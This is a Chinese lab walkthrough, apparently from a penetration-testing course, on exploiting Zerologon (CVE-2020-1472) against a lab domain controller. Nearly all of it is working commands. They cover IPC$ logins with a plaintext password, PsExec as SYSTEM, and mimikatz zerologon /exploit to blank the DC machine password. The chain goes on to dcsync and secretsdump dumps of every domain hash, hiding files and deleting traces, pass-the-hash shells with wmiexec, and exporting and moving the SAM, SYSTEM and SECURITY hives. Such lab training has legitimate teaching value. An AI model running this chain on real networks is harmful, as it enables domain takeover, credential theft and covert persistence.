---
title: "Netlogon 权限提升漏洞"
date: 2026-06-02T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试"]
description: "通过利用mimikatz的漏洞攻击模块，将域机器账户密码置空，并通过PTH 哈希传递获取shell，恢复域机器账户，了解并掌握漏洞原理以及PTH 哈希传递。"
images:
  - "/images/og/og-71a471e38b.png"
---

## 【实验目的】

通过利用mimikatz的漏洞攻击模块，将域机器账户密码置空，并通过PTH 哈希传递获取shell，恢复域机器账户，了解并掌握漏洞原理以及PTH 哈希传递。

## 【知识点】

Netlogon权限提升

## 【实验原理】

Netlogon远程协议（也称为MS-NRPC）是一个远程进程调用（RPC）接口，仅由连接到域的设备使用。MS-NRPC包括身份验证方法和建立Netlogon安全通道的方法。这些更新强制指定的Netlogon客户端行为，以便在成员计算机和Active Directory (AD)域控制器(DC)之间使用带有Netlogon安全通道的安全RPC。

Zerologon漏洞也称为CVE-2020-1472，它影响MS-NRPC所使用的加密身份验证方案（AES-CFB8），该方案具有多种用途，但最广为人知的原因是更改计算机帐户密码的能力，这可能导致Windows被攻击。该漏洞影响重大，风险评分达10.0满分。微软已在8月Patch Tuesday安全更新中将之修复。

## 【软件工具】

- 服务器：Windows Server 2008 1台；防火墙 1台；Windows 10 2台；Windows 2016 1台；
- 交换机/路由：交换机 4台；路由器 1台；
- 软件：PsExec；mimikatz；reinstall_original_pw；secretsdump；wmiexec；

## 【实验拓扑】

## 【实验预期】

1.利用mimikatz漏洞模块将域机器账户密码置空。
2.利用secretsdump和mimikatz读取域管理员和域机器账户的HASH NTLM值。
3.利用WMICexec工具远程管理域控。
4.利用reinstall_original_pw将域控机器账户密码恢复。

## 【实验步骤】

### 1.前期准备工作

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左下方的【攻击机2-Windows】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机2-Windows】界面。

双击打开桌面上的远程桌面，单击【连接】按钮，连接目标202.1.10.34服务器。

进入远程桌面窗口，关闭服务器管理器窗口，复制攻击机2-windows桌面【工具】→【pstools】的【PsExec.exe】文件至网站门户1【202.1.10.37】的桌面。

复制攻击机2-windows桌面【工具】→【wmiexec-pro】文件夹至网站门户1【202.1.10.37】的桌面。

在桌面shift+右键弹出菜单，选择【在此处打开命令提示符】。

弹出命令提示符窗口后，输入以下命令并按回车，使用net use命令使门户网站1【202.1.10.34】与内网域主机【10.0.18.22】之间建立ipc$连接。

```
net use \\10.0.18.22\ipc$ "Xw@A0107." /user:"xiaowang@zhida.com"
```

> 注：创建ipc格式为：【net use \\IP\ipc “密码” /user:“账户名” 】。
> 在第八单元的8.1子任务EarthWorm一级隧道代理得知10.0.18.22内网主机用户名为【xiaowang】，密码为【Xw@A0107.】。

输入【net use】命令并按回车，查看ipc是否建立成功，结果显示已成功建立ipc。

输入以下命令并按回车，当显示【<F=文件，D=目录>】，输入D。利用xopy命令将整个【wmiexec-pro】文件夹传到【10.0.18.22】的xiaowang账户的AppData目录下并创建test文件。

```
xcopy wmiexec-pro \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\test /S
```

输入以下命令并按回车，利用PsExec.exe远程连接10.0.18.22的ipc$，并成功进入【10.0.18.22】的cmd窗口。

```
PsExec.exe -accepteula \\10.0.18.22 -s cmd.exe
```

> 注：以下为参数解释：
> -accepteula参数=指定是否自动接受Microsoft软件许可条款。
> -s=指定在远程主机上以system账户来运行程序。

输入以下并按回车，使用cd命令进入xiaowang账户的AppData目录，并使用attrib命令隐藏test文件夹。

```
cd C:\Users\xiaowang.ZHIDA\AppData
attrib +h test
```

分别输入dir和【dir /a】查看是否隐藏成功，结果显示test文件夹已隐藏成功。

### 2.检测Netlogon漏洞

输入以下命令并按回车，使用net命令查询DC控制器的主机名和主机，结果显示为【WINDOWS2016$】此账户为域机器账号。

```
 net group "Domain Controllers" /domain
```

输入以下命令并按回车，使用mimikatz检测目标域控是否存在Netlogon权限提升漏洞。结果显示【Authentication：OK --vulnerable】，即证明目标域控存在Netlogon漏洞。

```
mimikatz.exe "lsadump::zerologon /target:zhida.com /account:WINDOWS2016$" exit 
```

> 注：以下为mimikatz参数详解：mimikatz自带集成的Netlogon漏洞攻击模块；
> lsadump::zerologon=使用；
> /target=指定目标主机；
> /account:指定账号，此处指定域机器账号WINDOWS2016$。

### 3.利用mimikatz漏洞攻击模块将域域控账号密码置空

输入以下命令并按回车，使用mimikatz将目标域控机器账号WINDOWS2016密码置空。结果显示【Authentication：OK --vulnerable】和【Set password ：OK --may be unstable】，已将域机器账号WINDOWS2016密码置空。

```
mimikatz.exe "lsadump::zerologon /target:zhida.com /account:WINDOWS2016$ /exploit" exit
```

> 注：以下为mimikatz参数详解：mimikatz自带集成的Netlogon漏洞攻击模块；
> /target=指定目标主机；
> /account=指定账号，此处指定域机器账号WINDOWS2016$。
> /exploit=执行攻击

### 4.利用mimikatz模块读取域管理员和域控机器密码的HASH NTLM值

#### （1）利用mimikatz获取域管理员密码的HASH值

输入以下命令并按回车，使用mimikatz的通过dcsync，使用域机器账号WINDOWS2016$密码置空状态，读取域管理员administrator的hash，读取后的hash为【2db79f8900e221527f3373b5381c60be】。

```
mimikatz.exe "lsadump::dcsync /domain:zhida.com /dc:WINDOWS2016.zhida.com /user:administrator /authuser:WINDOWS2016$ /authdomain:zhida /authpassword:"""""" /authntlm" exit
```

> 注：以下为mimikatz参数详解：mimikatz的dcsync模块获取查看域内指定用户信息；
> /domain=指定域名
> /dc=指定域管理组，此处为WINDOWS2016.zhida.com ;
> /user:=此处指定域管理员administrator，读取HASH NTLM值；
> /authdomain=指定域认证；
> /authuser=指定域认证账号，此处指定域机器账号WINDOWS2016$
> /authpassword=指定域机器密码，而现在已将域机器密码置空，所以此处为空凭据。
> /authntlm=指定读取ntlm hash值。

#### （2）利用mimikatz获取域控机器账号密码的HASH值

输入以下命令并按回车，使用mimikatz的通过dcsync，利用目录复制服务（DRS）从NTDS.DIT文件中检索密码哈希值，可以在域管权限下执行获取查看域内指定用户信息，包括NTLM哈希等，域管理员WINDOWS2016$的当前hash为【31d6cfe0d16ae931b73c59d7e0c089c0】，此hash值表示为空，置空之前的hash值为【997d64c82b3663e82f47bfdb1b675a02】。

```
mimikatz.exe "lsadump::dcsync /domain:zhida.com /dc:WINDOWS2016.zhida.com /user:WINDOWS2016$ /authuser:WINDOWS2016$ /authdomain:zhida /authpassword:"""""" /authntlm" exit
```

> 注：以下为mimikatz参数详解：mimikatz的dcsync模块获取查看域内指定用户信息；
> /domain=指定域名
> /dc=指定域管理组，此处为WINDOWS2016.zhida.com ;
> /user:=此处指定域机器账号WINDOWS2016，读取HASH NTLM值；
> /authdomain=指定域认证；
> /authuser=指定域认证账号，此处指定域机器账号WINDOWS2016$
> /authpassword=指定域机器密码，而现在已将域机器密码置空，所以此处为空凭据。
> /authntlm=指定读取ntlm hash值。

输入以下命令并按回车，将域管理员读取的所有数据保存为mimikatz.txt。

```
mimikatz.exe "lsadump::dcsync /domain:zhida.com /dc:WINDOWS2016.zhida.com /user:administrator /authuser:WINDOWS2016$ /authdomain:zhida /authpassword:"""""" /authntlm" exit >domain_hash.txt
```

### 5.利用secretsdump读取域管理员和域机器账号的NTLM值

#### （1）利用secretsdump获取域管理员密码的HASH值

输入以下命令并按回车，使用cd命令进入test文件夹，并使用secretsdump工具获取域管理员密码的HASH值。

```
cd test
secretsdump.exe zhida.com/WINDOWS2016$@10.0.30.169  -no-pass  -just-dc-user administrator
```

> 注：以下为secretsdump参数详解：
> -jush-dc-user=指定账户为administrator。
> -no-pass=指密码为空

### (2)利用secretsdump获取所有用户的HASH值

输入以下命令并按回车，使用secretsdump工具获取所有用户的的HASH值并保存至xiaowang的AppData目录下命名为`secretsdump.txt`。

```
secretsdump.exe zhida.com/WINDOWS2016$@10.0.30.169  -no-pass  -just-dc>..\secretsdump.txt
```

> 注：以下为secretsdump参数详解：
> -jush-dc=指所有域账户。
> -no-pass=指密码为空

在远程桌面shift+右键弹出菜单，选择【在此处打开命令提示符】。

输入以下命令并按回车，将xiaowang的AppData目录下的`mimikatz.txt`和`secretsdump.txt`下载到跳板机【门户网站1】的桌面，可看到【门户网站1】的桌面多了两个文件。

```
copy \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\domain_hash.txt
copy \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\secretsdump.txt 
```

回到远程命令提示符窗口，删除xiaowang的AppData目录下的`domain_hash.txt`和`secretsdump.txt`两个文件。

```
del ..\secretsdump.txt ..\domain_hash.txt
```

复制【门户网站1】的桌面`domain_hash.txt`和`secretsdump.txt`两个文件，粘贴至【攻击机2-windows】的桌面，以便后续进行维权。

双击打开`domain_hash.txt`和`secretsdump.txt`两个文件内容，可看到分别为域管理员和域所有用户的信息。

### 6.远程连接域

输入以下命令并按回车，使用wmiexec远程连接域控并使用域管理员的hash进行PTH攻击，成功后返回显示【C:\Windows\System32>】则表示已成功接入目标域控的服务器会话shell。

```
wmiexec-pro -hashes :2db79f8900e221527f3373b5381c60be zhida/administrator@10.0.30.169 exec-command -shell 
```

> 注：以下为wmiexec-pro参数详解：
> -hashes=指定HASH ，格式为`<LM:NT>`，冒号+NTLM值
> 域名/账号@域IP
> exec-command=使用命令执行模块
> -shell=返回一个shell，输入所有DOS命令并按回车，都需等待5s，方可返回所需内容。

输入whoami并按回车，返回当前用户权限为system。

输入以下命令并按回车，使用net use命令使域控【10.0.30.169】与内网域主机【10.0.18.22】之间建立ipc$连接。

```
net use \\10.0.18.22\ipc$ "Xw@A0107." /user:"xiaowang@zhida.com"
```

输入以下命令并按回车，使用reg命令分别导出注册表的【HKLM\SYSTEM】、【HKLM\SAM】、【HKLM\SECURITY】导出命名为【system】、【sam】、【security】这三个文件。

```
reg save HKLM\SYSTEM system
reg save HKLM\SAM sam
reg save HKLM\SECURITY  security
```

输入以下命令并按回车，利用copy上传【system】、【sam】、【security】这三个文件到xiaowang用户下的AppData\test目录。

```
copy system  \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\test
copy sam \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\test
copy security \\10.0.18.22\c$\Users\xiaowang.ZHIDA\AppData\test
```

输入以下命令并按回车，删除【system】、【sam】、【security】这三个文件。

```
del system sam security
```

### 7.域密码恢复

输入exit命令并按回车退出shell。

输入以下命令并按回车，secretsdump工具提取这三个文件中的hash，MACHINE.ACC后面的997d64c82b3663e82f47bfdb1b675a02就是域控机器账户的WINDOWS2016原始Hash，与mimikatz读取WINDOWS2016$原始Hash为一致,如下图所示。

```
secretsdump.exe -sam sam -system system -security security LOCAL
```

输入以下命令并按回车，使用reinstall_original_pw工具重置域控机器账户密码命令，完成后则显示【Success…】。

```
reinstall_original_pw.exe WINDOWS2016$ 10.0.30.169  997d64c82b3663e82f47bfdb1b675a02
```

> 注:漏洞利用过程中会重置域控存储在域中 (ntds.dit) 的凭证，而域控存储在域中的凭证与本地的注册表/lsass中的凭证不一致时，会导致目标域控脱域，所以在重置完域控凭证后要尽快恢复。

输入以下命令并按回车，secretsdump工具再次尝试是否域控密码恢复，结果【Remote Operations failed …】显示读取密码hash识别。

```
secretsdump.exe zhida.com/WINDOWS2016$@10.0.30.169  -no-pass  -just-dc-user administrator 
```

输入以下命令并按回车，依旧可以使用域管理员的hash进行PTH传递攻击，获取shell会话，可进行下一步的权限维持。

```
wmiexec-pro -hashes :2db79f8900e221527f3373b5381c60be zhida/administrator@10.0.30.169 exec-command -shell 
```

## 【实验结论】

通过上述操作，利用mimikatz的漏洞攻击模块，将域机器账户密码置空，并通过PTH 哈希传递获取shell，恢复域机器账户，了解并掌握漏洞原理以及PTH 哈希传递，符合实验预期。
